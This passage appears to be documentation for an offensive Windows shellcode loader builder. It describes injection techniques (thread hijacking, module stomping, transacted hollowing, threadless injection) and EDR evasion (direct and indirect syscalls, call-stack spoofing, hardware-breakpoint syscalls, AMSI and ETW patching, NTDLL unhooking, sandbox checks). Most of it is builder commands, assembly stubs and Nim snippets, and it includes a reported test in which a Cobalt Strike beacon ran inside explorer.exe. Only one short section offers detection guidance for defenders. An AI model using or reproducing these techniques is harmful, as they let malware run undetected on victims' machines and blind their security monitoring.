5. Switch to fiber (USER-MODE) ← **EDR CANNOT SEE**
6. Shellcode executes from combase.dll

**Memory attribution:** Appears to execute from combase.dll

**Stealth:** 9/10

#### 6. Fibers + Module Stomping + Caro-Kann (ULTIMATE)
```bash
--fibers --module-stomping --caro-kann --indirect-syscalls
```

**Flow:**
1. XOR encrypt shellcode
2. Convert thread to fiber
3. Map combase.dll, find entry point
4. Allocate RW for encrypted shellcode
5. Load Caro-Kann stub, patch eggs
6. Write stub to combase.dll entry point
7. Create fiber pointing to stub in combase.dll
8. Switch to fiber (USER-MODE) ← **EDR CANNOT SEE**
9. Stub (in combase.dll) sleeps 10s, decrypts, executes

**Combines:**
- User-mode threading (EDR blind)
- Memory scan evasion (encrypted during sleep)
- Module attribution (combase.dll)
- Indirect syscalls (no hooks)

**Stealth:** 11.5/10 ⭐⭐⭐⭐⭐

### Syscall Usage (Optimized v60+)

When using indirect/direct syscalls, Fibers initializes **1-3 syscalls** (down from 3, **0-67% reduction**):

**Plain Fibers (1 syscall)**:
1. **NtAllocateVirtualMemory** - Allocate RWX memory for shellcode

**Fibers + Caro-Kann (2 syscalls)**:
- Adds: **NtProtectVirtualMemory** - Change memory protections (RW → RX)

**Fibers + Module Stomping (2 syscalls)**:
1. **NtCreateSection** - Create image section from DLL
2. **NtMapViewOfSection** - Map DLL into memory

**Fibers + Module Stomping + Caro-Kann (3 syscalls)**:
1. **NtCreateSection** - Create image section from DLL
2. **NtMapViewOfSection** - Map DLL into memory
3. **NtAllocateVirtualMemory** - Allocate RW memory for encrypted payload

**Removed (conditional initialization)**:
- ❌ NtProtectVirtualMemory (plain fibers - uses VirtualProtect WinAPI)
- ❌ NtClose (all variants - uses CloseHandle WinAPI)

**Key Optimization**: Plain Fibers now only initializes NtAllocateVirtualMemory, with other syscalls conditionally loaded based on Caro-Kann/Module Stomping flags. Manual Fibers variant uses malloc/free instead of syscalls for maximum stealth (0 syscalls).

### APIs Used

- `ConvertThreadToFiber` - Convert current thread to fiber
- `CreateFiber` - Create new fiber with entry point
- `SwitchToFiber` - **USER-MODE ONLY** switch (EDR cannot see)
- `DeleteFiber` - Cleanup
- Syscalls (if enabled) for memory operations

---

## Thread Hijacking (WTH - Waiting Thread Hijack)

**Syscalls**: **8 syscalls** (optimized from 9, **11% reduction**)

### Overview

Hijacks a thread pool worker thread (WrQueue) in a remote process by modifying its stack to redirect execution to shellcode. Avoids creating new threads (no NtCreateThreadEx), providing strong EDR evasion.

### How It Works

```
1. Open target process (explorer.exe, chrome.exe, etc.)
2. Enumerate system threads (NtQuerySystemInformation)
3. Find WrQueue thread (thread pool worker in waiting state)
4. Read thread context (NtGetContextThread) - get RSP
5. Read return address from stack (NtReadVirtualMemory)
6. Allocate RWX memory for shellcode (NtAllocateVirtualMemory)
7. Write shellcode (NtWriteVirtualMemory)
8. Write shellcode address over return address on stack
9. When thread returns from wait, executes shellcode instead
```

### Usage

**Plain Thread Hijacking**:
```bash
./purpleshade_builder.exe build -i calc.bin -o payload.exe \
  --thread-hijack \
  --inject-process explorer.exe \
  --indirect-syscalls
```

**Thread Hijacking + Caro-Kann (10/10 stealth)**:
```bash
./purpleshade_builder.exe build -i loader.bin -o payload.exe \
  --thread-hijack \
  --caro-kann \
  --inject-process explorer.exe \
  --indirect-syscalls \
  --debug
```

### Syscall Usage (Optimized v59+)

When using indirect/direct syscalls, Thread Hijacking initializes **8 syscalls** (down from 9):

**Plain Thread Hijacking (8 syscalls)**:
1. **NtOpenProcess** - Open target process handle (NOW USES SYSCALL - bug fixed!)
2. **NtAllocateVirtualMemory** - Allocate shellcode memory in target
3. **NtProtectVirtualMemory** - Change memory protection
4. **NtWriteVirtualMemory** - Write shellcode to target
5. **NtQuerySystemInformation** - Enumerate all threads in system
6. **NtOpenThread** - Open WrQueue thread handle
7. **NtGetContextThread** - Read thread context (RSP register)
8. **NtReadVirtualMemory** - Read return address from thread's stack

**Thread Hijacking + Caro-Kann (8 syscalls)**:
- Same 8 syscalls, but writes Caro-Kann decryptor stub instead of raw shellcode

**Removed (11% reduction)**:
- ❌ NtClose (uses CloseHandle WinAPI instead)

**Critical Bug Fixed**: NtOpenProcess was always using OpenProcess WinAPI regardless of syscall mode - now properly conditional on `USE_INDIRECT_SYSCALLS` or `USE_DIRECT_SYSCALLS`.

### Evasion Benefits

✅ **No Thread Creation** - No NtCreateThreadEx call (hijacks existing thread)
✅ **Natural Execution** - Thread executes shellcode when returning from legitimate wait
✅ **Thread Pool Target** - WrQueue threads are common, legitimate Windows threads
✅ **Stack-Based Redirect** - Minimal memory manipulation (single pointer overwrite)
✅ **Caro-Kann Compatible** - Works with encrypted payloads and delayed execution

**Stealth:** 8/10 (10/10 with Caro-Kann)

---

## Module Stomping

**Syscalls**: **3-4 syscalls** (optimized from 6, **50-67% reduction**)

### Overview

Maps a legitimate Windows DLL (combase.dll) into memory and overwrites its entry point with shellcode. This provides memory attribution to a trusted module.

### How It Works

```
1. Open DLL file: CreateFileW("combase.dll")
2. Create image section: NtCreateSection(hFile, SEC_IMAGE)
3. Map DLL: NtMapViewOfSection(hSection, GetCurrentProcess())
4. Parse PE headers → find entry point RVA
5. Change entry point to RW: VirtualProtect(PAGE_READWRITE)
6. Write shellcode: copyMem(entryPoint, shellcode)
7. Restore protection: VirtualProtect(originalProtection)
8. Execute via fiber/thread/callback
```

### Five Variants

#### 1. Plain Module Stomping
```bash
--module-stomping
```
Stomps combase.dll entry point, executes via QueueUserAPC

#### 2. Module Stomping + Caro-Kann
```bash
--module-stomping --caro-kann
```
Writes Caro-Kann stub to DLL entry, stub decrypts shellcode

#### 3. Fibers + Module Stomping
```bash
--fibers --module-stomping
```
Fiber switches to stomped entry (user-mode only)

#### 4. Fibers + Module Stomping + Caro-Kann
```bash
--fibers --module-stomping --caro-kann
```
Fiber switches to Caro-Kann stub in combase.dll (ULTIMATE)

#### 5. Threadless + Module Stomping
```bash
--threadless --module-stomping  # ⚠️ Not implemented (stubs only)
```
Hooks export to point to stomped entry (no thread creation)

**Status**: ⚠️ Compilation works, execution stubs not implemented

### Evasion Benefits

✅ **Legitimate Memory Attribution** - Shellcode from combase.dll
✅ **Trusted Module** - combase.dll is signed Microsoft DLL
✅ **No Suspicious Allocations** - Uses existing mapped memory
✅ **Bypasses Memory Scans** - Appears as legitimate module code

**Stealth:** 8/10 (9-11.5/10 when combined)

### Syscall Usage (Optimized v60+)

When using indirect/direct syscalls, Module Stomping initializes **3-4 syscalls** (down from 6):

**Plain Module Stomping (3 syscalls)**:
1. **NtCreateSection** - Create image section from DLL file
2. **NtMapViewOfSection** - Map DLL into process memory
3. **NtCreateThreadEx** - Create thread at stomped entry point

**Module Stomping + Caro-Kann (4 syscalls)**:
- Adds: **NtAllocateVirtualMemory** - Allocate RW memory for encrypted payload

**Module Stomping + Callback (2 syscalls)**:
- Removes NtCreateThreadEx (uses callback mechanism instead)
- Only uses: NtCreateSection, NtMapViewOfSection

**Removed (50% reduction)**:
- ❌ NtAllocateVirtualMemory (plain version uses malloc/dealloc instead)
- ❌ NtProtectVirtualMemory (uses VirtualProtect WinAPI instead)
- ❌ NtClose (uses CloseHandle WinAPI instead)

**Critical Bug Fixed**: Missing NtAllocateVirtualMemory for Caro-Kann variant (would crash at runtime) - now conditional.

---

## Transacted Hollowing

### Overview

NTFS transaction-based process hollowing. Shellcode is written to a transacted file, a section is created from it, then the transaction is rolled back — the file disappears from disk but the section handle remains valid. The shellcode is then copied from the section into the target process with proper RX protection.

### Why Use This

- **Anti-forensics**: Transacted file is rolled back — no artifact on disk
- **Process Hollowing alternative**: Process Hollowing is broken on Win11 24H2; Transacted Hollowing still works
- **Spawn-only**: Creates its own suspended process (like Process Hollowing)
- **Compatible with**: All syscall modes (indirect/direct/HWBP), PPID spoofing, Block Non-MS DLLs

### Syscall Chain

1. `CreateTransaction()` — create NTFS transaction (WinAPI, dynamic load from ktmw32.dll)
2. `CreateFileTransactedW()` — create file within transaction (WinAPI, dynamic load from kernel32.dll)
3. `WriteFile()` — write shellcode to transacted file
4. `NtCreateSection(SEC_COMMIT, PAGE_READWRITE)` — create section from transacted file
5. `CloseHandle()` — close transacted file
6. `RollbackTransaction()` — file disappears from disk
7. `NtMapViewOfSection()` — map section locally (read shellcode)
8. `NtAllocateVirtualMemory()` — allocate RW memory in target
9. `NtWriteVirtualMemory()` — write shellcode to target
10. `NtProtectVirtualMemory()` — protect shellcode to RX
11. `NtUnmapViewOfSection()` — unmap local view
12. PEB parsing → find entry point (same as Process Hollowing)
13. `NtWriteVirtualMemory()` — write 12-byte jump stub to entry point
14. `NtResumeThread()` — resume suspended thread

### Technical Notes

- **SEC_COMMIT, not SEC_IMAGE**: Raw shellcode requires `SEC_COMMIT`. `SEC_IMAGE` needs valid PE headers.
- **PAGE_READWRITE limitation**: Transacted file handles reject `PAGE_EXECUTE_*` for section creation. Shellcode is staged via the section mapping, then copied to a proper `NtAllocateVirtualMemory` + `NtProtectVirtualMemory(PAGE_EXECUTE_READ)` allocation in the target.
- **Transaction APIs**: `CreateTransaction` and `RollbackTransaction` from ktmw32.dll, `CreateFileTransactedW` from kernel32.dll — all loaded dynamically via `GetProcAddress` to avoid IAT entries.

### Usage

```bash
# Basic
./purpleshade build -i shellcode.bin -o payload.exe --transacted-hollowing

# Custom target process
./purpleshade build -i shellcode.bin -o payload.exe --transacted-hollowing notepad.exe

# With syscalls + evasion
./purpleshade build -i shellcode.bin -o payload.exe --transacted-hollowing --indirect-syscalls --rc4-encrypt --amsi-patch --etw-patch

# With PPID spoofing + HWBP
./purpleshade build -i shellcode.bin -o payload.exe --transacted-hollowing --ppid-spoof explorer.exe --block-non-ms-dlls --hwbp-syscalls
```

---

## Exception Dispatcher Bypass

### Overview

Hooks `KiUserExceptionDispatcher` to intercept exceptions and redirect execution to shellcode via hardware breakpoints. Bypasses EDR hooks on thread creation APIs.

### How It Works

```
1. Allocate RW memory for shellcode
2. Write shellcode
3. Set hardware breakpoint on shellcode address (DR0)
4. Configure debug registers:
   - DR0 = shellcode address
   - DR7 = Enable DR0, trigger on execute
5. Hook KiUserExceptionDispatcher:
   - Read original first 5 bytes
   - Write JMP to custom dispatcher
6. Trigger exception (divide by zero)
7. Windows calls KiUserExceptionDispatcher
8. Redirects to custom handler
9. Custom handler:
   - Checks if DR0 triggered
   - If yes: unhooks KiUserExceptionDispatcher, jumps to shellcode
   - If no: forwards to original handler
```

### Usage

```bash
./purpleshade_builder.exe build -i calc.bin -o payload.exe \
  --exception-dispatcher \
  --indirect-syscalls
```

### Evasion Benefits

✅ **No Thread Creation** - No CreateThread/NtCreateThreadEx calls
✅ **Hardware Breakpoints** - Legitimate Windows debugging feature
✅ **Exception Handling** - Appears as normal exception flow
✅ **Self-Unhooking** - Cleans up after triggering

**Stealth:** 8/10

---

## Threadless Injection

### Overview

Hooks an exported function in a target process to redirect execution to shellcode when a legitimate thread calls the hooked export. No CreateThread/NtCreateThreadEx calls - the shellcode runs in the context of an existing legitimate thread.

Based on [CCob's ThreadlessInject](https://github.com/CCob/ThreadlessInject).

### How It Works

```
1. Find target process (explorer.exe, etc.)
2. Find frequently-called export (NtWaitForMultipleObjects)
3. Read original 8 bytes from export
4. Allocate memory within 2GB of export (for relative call)
5. Write loader stub + shellcode to allocated memory
6. Patch export with 5-byte relative CALL to loader
7. Wait for legitimate thread to call the export
8. Loader executes:
   a. Restore original 8 bytes to export
   b. Call shellcode
   c. Restore registers
   d. Jump back to original export
9. Process continues normally
```

### Usage

```bash
# Basic threadless injection
./purpleshade_builder.exe build -i payload.bin -o loader.exe \
  --threadless --inject-process explorer.exe --indirect-syscalls

# With encryption
./purpleshade_builder.exe build -i payload.bin -o loader.exe \
  --threadless --inject-process explorer.exe --indirect-syscalls --aes-encrypt
```

### ⚠️ CRITICAL: Shellcode Requirements

**Threadless injection requires shellcode that RETURNS (ends with RET instruction).**

The loader stub calls your shellcode and expects it to return so it can:
1. Restore registers
2. Jump back to the original hooked export
3. Allow the legitimate thread to continue normally

**Shellcode that works:**
- Beacon/implant shellcode (spawns thread, returns)
- Position-independent code that returns after execution

**Shellcode that DOES NOT work:**
- `calc.bin` style shellcode that calls `ExitThread` or `ExitProcess`
- Shellcode that doesn't return (infinite loops, etc.)

If your shellcode calls `ExitThread`, the legitimate thread will terminate and likely crash the target process.

### Target Process Selection

Choose processes that frequently call the hooked export:
- **explorer.exe** - Highly active, calls `NtWaitForMultipleObjects` constantly
- **RuntimeBroker.exe** - Good alternative
- **svchost.exe** - Many instances, very active

**Avoid:**
- **notepad.exe** (when idle) - Rarely calls wait functions
- Processes that might be closed by user

### APIs Used

**With Syscalls (`--indirect-syscalls` or `--direct-syscalls`):**
- `NtOpenProcess` - Open target process
- `NtAllocateVirtualMemory` - Allocate loader memory (within 2GB of export)
- `NtWriteVirtualMemory` - Write loader stub + shellcode
- `NtProtectVirtualMemory` - Set memory protections (RW → RX)
- `ReadProcessMemory` - Read original export bytes, monitor hook

**Without Syscalls (WinAPI):**
- `OpenProcess` - Open target process
- `VirtualAllocEx` - Allocate loader memory
- `WriteProcessMemory` - Write loader stub + shellcode
- `VirtualProtectEx` - Set memory protections
- `ReadProcessMemory` - Read original export bytes, monitor hook

**Always WinAPI:**
- `GetModuleHandleA` - Get ntdll base address
- `CreateToolhelp32Snapshot` / `Process32First` / `Process32Next` - Find target process

### Evasion Benefits

✅ **No Thread Creation** - No CreateThread/NtCreateThreadEx/NtCreateRemoteThread
✅ **Legitimate Thread Context** - Runs as existing thread in target process
✅ **Self-Restoring** - Hook automatically removed after trigger
✅ **Memory Within Module Range** - Allocated near ntdll.dll

**Stealth:** 8.5/10

### Syscall Usage (Optimized v60+)

When using indirect/direct syscalls, Threadless initializes **4 syscalls** (down from 6, **33% reduction**):

1. **NtOpenProcess** - Open target process
2. **NtAllocateVirtualMemory** - Allocate loader memory within 2GB of export
3. **NtWriteVirtualMemory** - Write loader stub + shellcode + patch export
4. **NtProtectVirtualMemory** - Set memory protections (RW → RX)

**Removed (33% reduction)**:
- ❌ NtCreateThreadEx (threadless = no thread creation)
- ❌ NtClose (uses CloseHandle WinAPI instead)

**Key Advantage**: Unlike traditional injection that requires 5-6 syscalls including NtCreateThreadEx, Threadless leverages existing threads in the target process, eliminating thread creation syscalls entirely. Combined with conditional initialization, this achieves 33% syscall reduction while maintaining stealth.

### Threadless + Caro-Inline Combination

**Status**: ✅ **FULLY IMPLEMENTED** - Working with loader.bin (beacons), stable with explorer.exe

The `--threadless --caro-inline` combination hooks an export in a target process to redirect execution to a runtime-generated polymorphic decryptor stub that sleeps, decrypts, and executes the shellcode.

**Stealth:** 10/10 (No thread + export hook + XOR32 encryption + delayed execution + runtime polymorphism)

#### How It Works

**Memory Layout:**
```
Target Process (explorer.exe):
┌─────────────────────────────────────┐
│ RW Memory - Encrypted Shellcode     │ ← XOR32 encrypted (anywhere in process)
│ Size: Variable (757KB for beacon)   │
│ Key: Random per-execution (0x20E06FCF)
└─────────────────────────────────────┘
┌─────────────────────────────────────┐
│ RX Memory - Combined Payload        │ ← Allocated within 2GB of export
│ ├─ Threadless Loader (56 bytes)    │   5-byte hook calls here
│ │  - Saves registers                │
│ │  - Restores export bytes          │
│ │  - Calls Caro-Inline stub         │
│ │  - Restores registers             │
│ │  - Returns to export              │
│ └─ Caro-Inline Stub (189-244 bytes)│   Runtime polymorphic!
│    - Sleep 10s                       │
│    - XOR decrypt shellcode           │
│    - NtProtectVirtualMemory RW→RX    │
│    - Jump to decrypted shellcode     │
└─────────────────────────────────────┘
```

**Execution Flow:**
1. Find target process (explorer.exe)
2. Find frequently-called export (`NtWaitForMultipleObjects`)
3. Read original 8 bytes from export
4. Generate random XOR32 key
5. Encrypt shellcode with XOR32
6. Allocate RW memory for encrypted shellcode
7. Get `Sleep` and `NtProtectVirtualMemory` addresses (KnownDLLs)
8. Generate polymorphic Caro-Inline stub (runtime unique!)
9. Create combined [threadless + caro-inline] payload
10. Allocate RX memory within 2GB of export
11. Write combined payload to RX memory
12. Change export protection to RWX
13. Hook export with 5-byte relative CALL
14. Wait for legitimate thread to call export
15. Threadless loader executes:
    - Restore original export bytes
    - Call Caro-Inline stub (offset +56)
16. Caro-Inline stub executes:
    - Sleep 10 seconds (evade scans)
    - XOR decrypt shellcode in RW memory
    - Protect shellcode to RX
    - Jump to decrypted shellcode
17. Process continues normally

#### Usage Examples

**Basic Combination:**
```bash
./purpleshade_builder.exe build -i loader.bin -o threadless_inline.exe \
  --threadless \
  --inject-process explorer.exe \
  --caro-inline \
  --indirect-syscalls \
  --debug
```

**With Custom Sleep Time:**
```bash
./purpleshade_builder.exe build -i loader.bin -o threadless_inline.exe \
  --threadless \
  --inject-process explorer.exe \
  --caro-inline \
  --indirect-syscalls \
  --caro-sleep 5000 \
  --debug
```

#### Evasion Benefits

✅ **All Threadless benefits:**
- No CreateThread/NtCreateThreadEx (hijacks existing thread)
- Legitimate thread context (runs as existing thread)
- Self-restoring hook (export bytes restored)
- Memory near ntdll.dll

✅ **All Caro-Inline benefits:**
- Runtime polymorphic stub (unique per-execution)
- XOR32 encrypted shellcode (DWORD-aligned)
- 10-second delay before decryption
- Two-stage memory (RW encrypted + RX stub)

✅ **Combined advantages:**
- No suspicious thread creation
- Encrypted during memory scans
- Random XOR key per execution
- Polymorphic stub defeats YARA signatures
- Combined payload size: 245-300 bytes (varies per run)

#### Technical Details

**Threadless Loader Stub** (56 bytes):
```
0x00: pop rax              ; Get return address
0x01: sub rax, 5           ; Calculate export address
0x05: push rax             ; Save for later jmp
0x06: push rcx, rdx, r8-r11; Save registers
0x16: mov rcx, [original]  ; Load original 8 bytes
0x26: mov [rax], rcx       ; Restore export
0x29: sub rsp, 0x40        ; Shadow space
0x33: call +0x11           ; Call Caro-Inline stub (offset +56)
0x38: add rsp, 0x40        ; Cleanup shadow space
0x42: pop r11, r10, r9, r8, rdx, rcx
0x52: pop rax              ; Get export address
0x53: jmp rax              ; Return to export
```

**Caro-Inline Stub** (189-244 bytes, polymorphic):
- Entry NOP sled: 0-6 bytes (random variants)
- Stack frame: 96-160 bytes (random, 16-byte aligned)
- Garbage instructions: 0-8 bytes after Sleep
- Jump method: jmp rax or push rax; ret (random)
- Size varies every execution!

**Memory Protection Sequence:**
```
1. Export: RX → RWX (for hook writing)
2. Loader + Stub: RW → RX (after writing)
3. Shellcode: RW (encrypted) → RX (after decryption by stub)
4. Export: RWX → RX (after hook triggers)
```

#### Target Process Selection

**Best Targets** (processes with frequent `NtWaitForMultipleObjects` calls):

| Process | Frequency | Notes |
|---------|-----------|-------|
| explorer.exe | Very High | Desktop shell, constantly waiting for events |
| RuntimeBroker.exe | High | UWP app manager, active |
| svchost.exe | High | Many instances, very active |
| chrome.exe | Medium | Browser with many tabs |

**Avoid:**
- Processes that may exit (notepad.exe when idle)
- Protected processes (System, csrss.exe)

**Default:** explorer.exe (most reliable, always running)

#### Testing Results

**Test Configuration:**
- Payload: loader.bin (Cobalt Strike beacon, 757KB)
- Target: explorer.exe (PID 7460)
- Syscalls: Indirect (Halo's Gate)
- XOR Key: 0x20E06FCF (random)

**Memory Layout Observed:**
```
0x0A390000: Encrypted shellcode (757020 bytes, RW)
0x7FF999740000: Threadless loader (56 bytes, RX)
0x7FF999740038: Caro-Inline stub (189 bytes, RX)
Total: 757265 bytes (245 bytes within 2GB of export)
```

**Execution Timeline:**
- T+0ms: Hook written to `NtWaitForMultipleObjects`
- T+3000ms: Legitimate thread calls export, hook triggers
- T+3000ms: Threadless loader restores export, calls stub
- T+13000ms: Caro-Inline stub decrypts after 10s sleep
- T+13001ms: Beacon executes, connects successfully
- Result: ✅ **STABLE** - Explorer survives, beacon persistent

**Success Criteria Met:**
- ✅ Hook triggers when legitimate thread calls export
- ✅ Threadless loader restores export correctly
- ✅ Caro-Inline stub generates with polymorphism
- ✅ XOR32 encryption/decryption works
- ✅ Sleep delays execution (10 seconds)
- ✅ Shellcode executes successfully
- ✅ Target process survives (explorer.exe alive)

#### Syscall Usage

When using indirect/direct syscalls, Threadless + Caro-Inline initializes **4 syscalls**:

1. **NtOpenProcess** - Open target process
2. **NtAllocateVirtualMemory** (x2) - Allocate RW for encrypted shellcode, RX for combined payload
3. **NtWriteVirtualMemory** (x2) - Write encrypted shellcode, write combined loader+stub, hook export
4. **NtProtectVirtualMemory** - Set memory protections (RW → RX for combined payload)

**With WinAPI Fallback:**
- Uses `OpenProcess`, `VirtualAllocEx`, `WriteProcessMemory`, `VirtualProtectEx`

#### Limitations

⚠️ **Requires Legitimate Thread Activity:**
- Target process must have threads that call the hooked export
- explorer.exe is ideal (constantly calls `NtWaitForMultipleObjects`)
- Idle processes may have long delays before hook triggers

⚠️ **2GB Memory Constraint:**
- Threadless loader must be within 2GB of hooked export (5-byte relative call)
- Uses `findMemoryHole()` to search for suitable address
- Rarely an issue in practice

⚠️ **Beacon Recommended:**
- Short-lived payloads (calc.bin) may crash target after exit
- Use loader.bin (beacons) for maximum stability

#### Implementation Files

- `injection/threadless.nim:248-273` - `generateLoaderWithCaroInline()` procedure
- `loader/execution.nim:2937-3020` - Caro-Inline integration in threadless block
- `crypto/carokann_inline.nim` - Polymorphic stub generator

**Intended Stealth:** 10/10 (No thread + export hook + XOR32 encryption + 10s delay + runtime polymorphism)

---

## Syscall Techniques

### 1. Direct Syscalls (Hell's Gate)

**Command:** `--direct-syscalls`

**Description:** Directly invokes syscalls from your code, bypassing userland hooks.

**How it works:**
```nim
# Find syscall number from NTDLL
proc findSyscallNumber(funcName: string): uint16 =
  # Parse NTDLL.dll
  # Find: mov eax, <SSN>; syscall; ret
  # Extract SSN
  return SSN

# Execute syscall directly
proc NtAllocateVirtualMemory(...): NTSTATUS =
  asm """
    mov r10, rcx
    mov eax, SSN  # From Hell's Gate
    syscall
    ret
  """
```

**Pros:** Bypasses userland hooks
**Cons:** Suspicious call stack (return address in your code, not NTDLL)

**Stealth:** 7/10

### 2. Indirect Syscalls (Halo's Gate + Freshy Calls)

**Command:** `--indirect-syscalls`

**Description:** Finds clean syscall instructions in NTDLL and jumps to them, creating legitimate call stacks.

**How it works:**
```nim
# 1. Halo's Gate: Find clean syscall in NTDLL
proc findCleanSyscall(): ptr =
  # Scan NTDLL for unhooked syscall instruction
  # Return address of: syscall; ret

# 2. Freshy Calls: Create trampoline
#    Allocate trampoline memory (4096 bytes)
#    For each syscall:
#      mov r10, rcx
#      mov eax, SSN
#      jmp [NTDLL syscall address]

# 3. Call trampoline (return address = NTDLL, looks legitimate!)
```

**Pros:**
- Bypasses userland hooks
- Legitimate call stack (return address in NTDLL)
- Hardest to detect

**Cons:** More complex

**Stealth:** 9.5/10

### 3. Exception Dispatcher

**Command:** `--exception-dispatcher`

See [Exception Dispatcher Bypass](#exception-dispatcher-bypass) section above.

**Stealth:** 8/10

### 4. Stack Spoofing (SilentMoonwalk)

**Command:** `--stack-spoof`

**Description:** ROP gadget-based call stack spoofing that makes syscalls appear to originate from legitimate Windows modules (KERNELBASE.DLL).

**How it works:**
```nim
# ONE-TIME: Initialize gadget discovery (10-50ms at startup)
initStackMoonwalk()
  # Finds 4 ROP gadgets in KERNELBASE.DLL:
  #  1. UWOP_SET_FPREG frame (first fake frame)
  #  2. UWOP_PUSH_NONVOL(RBP) frame (second fake frame)
  #  3. JMP [RBX] desync gadget (0xFF 0x23)
  #  4. ADD RSP, X; RET gadget (0x48 0x83 0xC4 XX 0xC3)

# PER-SYSCALL: Build fake call stack (<1ms overhead)
proc callSpoofed*(ssn: DWORD, funcAddr: pointer, ...): uint64
  # 1. Build fake KERNELBASE.DLL frames on stack
  # 2. Plant ROP gadgets at calculated offsets
  # 3. Execute syscall;ret → ADD RSP,X;RET → JMP [RBX] → restore
  # 4. EDR sees KERNELBASE frames, real code returns normally
```

**ROP Chain Flow:**
```
REAL EXECUTION:
Your Code → spoofCall() → syscall;ret → ADD RSP,X;RET → JMP [RBX] → restore → return

EDR UNWINDING (what EDR sees):
ntdll!syscall → JMP [RBX] gadget → KERNELBASE!Frame2 → KERNELBASE!Frame1
```

**Key Technique**: Desynchronization
- Real execution uses `JMP [RBX]` to return (RBX points to restore label)
- EDR's stack unwinding uses UNWIND_INFO metadata (follows fake frames)
- JMP instruction is **never executed** during unwinding → desync!

**Usage:**
```bash
# Basic usage (works with any injection technique)
./purpleshade_single.exe build -i beacon.bin -o payload.exe --indirect-syscalls --stack-spoof

# Combined with other evasions
./purpleshade_single.exe build -i beacon.bin -o payload.exe \
  --indirect-syscalls \
  --stack-spoof \
  --caro-kann \
  --unhook
```

**Spoofed Syscalls:**
- `NtAllocateVirtualMemory` (6 arguments)
- `NtProtectVirtualMemory` (5 arguments)
- `NtQueueApcThread` (5 arguments)

**Performance:**
- Initialization: 10-50ms (one-time at startup)
- Per-syscall: <1ms overhead (pure inline assembly)
- Memory: ~240 bytes (global SPOOFER struct)

**What EDRs See:**
```
WITHOUT spoofing:
ntdll!NtWriteVirtualMemory
malware.exe!0x1234  ← SUSPICIOUS!

WITH spoofing:
ntdll!NtWriteVirtualMemory
KERNELBASE!0x7FFB27612E29  ← LEGITIMATE!
KERNELBASE!0x7FFB27661510
```

**Pros:**
- Defeats call stack analysis
- Near-zero performance overhead
- Works with all injection techniques
- Production-ready (based on APT malware technique)

**Cons:**
- Windows version dependent (gadget offsets vary)
- Requires indirect syscalls for full effectiveness
- One evasion layer (combine with others)

**Stealth:** 9/10

**Documentation**: See `docs/STACK_SPOOF.md` for complete technical details, bug fixes, and implementation notes.

### 5. Hardware Breakpoint Syscalls

**Command:** `--hwbp-syscalls`

**Description:** Eliminates the `syscall` instruction from loader code entirely. Uses hardware debug registers (DR0) and a Vectored Exception Handler (VEH) to redirect execution to a legitimate `syscall;ret` in ntdll.

**How it works:**
```
1. Init phase:
   - Register VEH via AddVectoredExceptionHandler (first handler)
   - Find clean syscall;ret (0F 05 C3) address in ntdll via NtClose

2. Per-syscall (two-stage VEH):
   Stage 1: Set DR0 without SetThreadContext
     - Store SSN + target Nt* function address in globals
     - Trigger INT 3 (inline ASM)
     - VEH catches EXCEPTION_BREAKPOINT (0x80000003)
     - Handler sets DR0 = funcAddr, enables DR7
     - Handler increments RIP past INT 3, returns CONTINUE_EXECUTION

   Stage 2: Intercept and redirect
     - Call target Nt* function at its real ntdll address
     - CPU hits DR0 → raises EXCEPTION_SINGLE_STEP (0x80000004)
     - VEH handler:
       - Sets R10 = RCX (syscall convention)
       - Sets RAX = SSN
       - Sets RIP = syscall;ret address in ntdll
       - Clears DR0/DR7
     - Execution resumes at legitimate ntdll syscall;ret
     - Syscall executes with correct args, returns normally
```

**Key Design: Typed Function Pointers**
```nim
# Compiler sets up RCX/RDX/R8/R9 per x64 calling convention
# DR0 fires BEFORE any code at funcAddr runs
# VEH redirects to syscall;ret with SSN and args intact
type HwbpFunc6 = proc(a1, a2, a3, a4, a5, a6: pointer): NTSTATUS {.stdcall.}

proc hwbpCall6(ssn: DWORD, funcAddr: pointer, a1..a6: pointer): NTSTATUS =
  hwbpTargetSSN = ssn
  hwbpTargetFunc = cast[uint64](funcAddr)
  hwbpActive = true
  {.emit: """__asm__ __volatile__("int3");""".}  # Stage 1
  return cast[HwbpFunc6](funcAddr)(a1, a2, a3, a4, a5, a6)  # Stage 2
```

**Usage:**
```bash
# Basic usage
./purpleshade_builder.exe build -i beacon.bin -o payload.exe --hwbp-syscalls

# With encryption
./purpleshade_builder.exe build -i beacon.bin -o payload.exe --hwbp-syscalls --aes

# With spawn process
./purpleshade_builder.exe build -i beacon.bin -o payload.exe \
  --hwbp-syscalls \
  --spawn-process "C:\Windows\System32\notepad.exe"
```

**Mutually exclusive with:** `--direct-syscalls`, `--indirect-syscalls`, `--stack-spoof`

**Pros:**
- No `syscall` instruction in loader binary at all
- No RWX allocation, no trampoline
- DR0 setup without SetThreadContext (avoids EDR monitoring)
- Call stack shows legitimate ntdll syscall address
- Extremely hard to signature

**Cons:**
- VEH registration via AddVectoredExceptionHandler is detectable
- Frequent EXCEPTION_BREAKPOINT + EXCEPTION_SINGLE_STEP pairs are behavioral indicators
- DR register modifications visible in ETW thread context events
- Slightly higher overhead than direct/indirect syscalls (two exceptions per call)

**Detection guidance (blue team):**
- `AddVectoredExceptionHandler` from non-system module
- Frequent EXCEPTION_BREAKPOINT + EXCEPTION_SINGLE_STEP pairs
- DR register modifications in ETW thread context events
- INT 3 instructions in non-debugger code
- Syscall return address in ntdll but call originated from suspicious module

**Stealth:** 9.5/10

---

## Evasion Techniques

### AMSI Bypass

**Flag:** `--amsi-patch` (OFF by default)

**Method:** Memory patching of `AmsiScanBuffer`

**How it works:**
```nim
# Patch AmsiScanBuffer to always return AMSI_RESULT_CLEAN
# Original: AMSI scans buffers
# Patched:  mov eax, 0x80070057; ret (E_INVALIDARG)
```

### ETW Patching

**Flag:** `--etw-patch` (OFF by default)

**Method:** Memory patching of `EtwEventWrite`

**How it works:**
```nim
# Patch EtwEventWrite to do nothing
# Blocks telemetry to SIEM/EDR
# Original: Writes events to ETW
# Patched:  xor eax, eax; ret (success, but does nothing)
```

### NTDLL Unhooking

**Flag:** `--unhook` (OFF by default)

**Method:** Fresh NTDLL restoration from disk

**How it works:**
```nim
# 1. Open clean NTDLL.dll from System32
# 2. Map it into memory
# 3. Copy .text section over hooked NTDLL
# 4. Result: Fresh, unhooked NTDLL
```

### API Hammering

**Flag:** `--api-hammer` (OFF by default)

**Method:** Sleep obfuscation + sandbox detection

**How it works:**
```nim
# Call Sleep many times with small delays
# Sandboxes skip sleeps → timing inconsistency detected
# Real systems: accurate timing
for i in 0..100:
  let start = getTime()
  Sleep(10)
  let end = getTime()
  if (end - start) < 5ms:
    # Sandbox detected! Sleep skipped
    quit()
